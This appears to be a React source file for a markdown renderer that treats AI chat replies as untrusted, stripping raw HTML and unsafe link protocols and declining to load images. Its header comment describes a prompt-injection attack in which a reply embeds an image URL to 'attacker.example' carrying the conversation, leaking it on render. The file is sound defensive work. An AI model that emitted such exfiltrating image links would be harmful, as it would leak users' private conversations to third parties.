import { memo, useMemo, useState } from "react";
import Markdown, { defaultUrlTransform } from "react-markdown";
import remarkGfm from "remark-gfm";
import { highlight, resolveLanguage } from "../../lib/prism";
import { CheckIcon, CopyIcon, ExternalIcon } from "../fx/Icons";

/*
 * Markdown for AI replies, which are untrusted content.
 *
 * - Raw HTML in the reply is never rendered (react-markdown escapes it; no
 *   rehype-raw plugin is used).
 * - Links: only http(s) and mailto survive; javascript:, data: and the like
 *   are removed. External links open in a new tab without referrer or
 *   window.opener access.
 * - Images are NOT loaded. A prompt-injected reply could otherwise embed
 *   ![](https://attacker.example/?q=<conversation>) and leak the chat the
 *   moment it renders. The alt text is shown with a link the user can choose
 *   to open.
 * - Code is escaped by Prism before it is highlighted.
 */

const SAFE_PROTOCOL = /^(https?:|mailto:)/i;

const urlTransform = (url) => {
  const cleaned = defaultUrlTransform(url);
  if (!cleaned) return "";
  if (cleaned.startsWith("#") || cleaned.startsWith("/")) return cleaned;
  return SAFE_PROTOCOL.test(cleaned) ? cleaned : "";
};

const textOf = (node) => {
  if (node == null || typeof node === "boolean") return "";
  if (typeof node === "string" || typeof node === "number") return String(node);
  if (Array.isArray(node)) return node.map(textOf).join("");
  return textOf(node.props?.children);
};

const CodeBlock = ({ children }) => {
  const [copied, setCopied] = useState(false);

  const child = Array.isArray(children) ? children[0] : children;
  const rawLang =
    /language-([\w+#-]+)/.exec(child?.props?.className || "")?.[1] || "";
  const code = textOf(child?.props?.children).replace(/\n$/, "");
  const language = resolveLanguage(rawLang);

  const html = useMemo(
    () => (language ? highlight(code, language) : null),
    [code, language],
  );

  const copy = async () => {
    try {
      await navigator.clipboard.writeText(code);
      setCopied(true);
      setTimeout(() => setCopied(false), 1500);
    } catch {
      // Clipboard can be blocked by the browser; nothing to do.
    }
  };

  return (
    <div className="code-block">
      <div className="code-block-header">
        <span className="code-block-lang">{rawLang || "text"}</span>
        <button
          type="button"
          onClick={copy}
          className="code-copy"
          data-copied={copied}
          aria-label={copied ? "Code copied" : "Copy code"}
        >
          {copied ? (
            <CheckIcon size={13} strokeWidth={2.4} className="check-draw" />
          ) : (
            <CopyIcon size={13} />
          )}
          {copied ? "Copied" : "Copy"}
        </button>
      </div>
      <pre>
        {html ? (
          <code
            className={`language-${language}`}
            // Safe: Prism.highlight escapes the code before adding spans.
            dangerouslySetInnerHTML={{ __html: html }}
          />
        ) : (
          <code>{code}</code>
        )}
      </pre>
    </div>
  );
};

const components = {
  pre: CodeBlock,
  a: ({ href, children }) => {
    if (!href) return <span>{children}</span>;
    const internal = href.startsWith("#") || href.startsWith("/");
    return (
      <a
        href={href}
        {...(internal
          ? {}
          : { target: "_blank", rel: "noopener noreferrer nofollow" })}
      >
        {children}
      </a>
    );
  },
  img: ({ src, alt }) => (
    <span className="md-image-placeholder">
      <ExternalIcon size={13} />
      {src ? (
        <a href={src} target="_blank" rel="noopener noreferrer nofollow">
          {alt || "Image link"}
        </a>
      ) : (
        alt || "Image"
      )}
    </span>
  ),
  table: ({ children }) => (
    <div className="md-table">
      <table>{children}</table>
    </div>
  ),
};

// Hoisted so the parser options are the same object on every render.
const remarkPlugins = [remarkGfm];

const SafeMarkdown = ({ children }) => (
  <Markdown
    remarkPlugins={remarkPlugins}
    components={components}
    urlTransform={urlTransform}
    skipHtml
  >
    {children}
  </Markdown>
);

export default memo(SafeMarkdown);
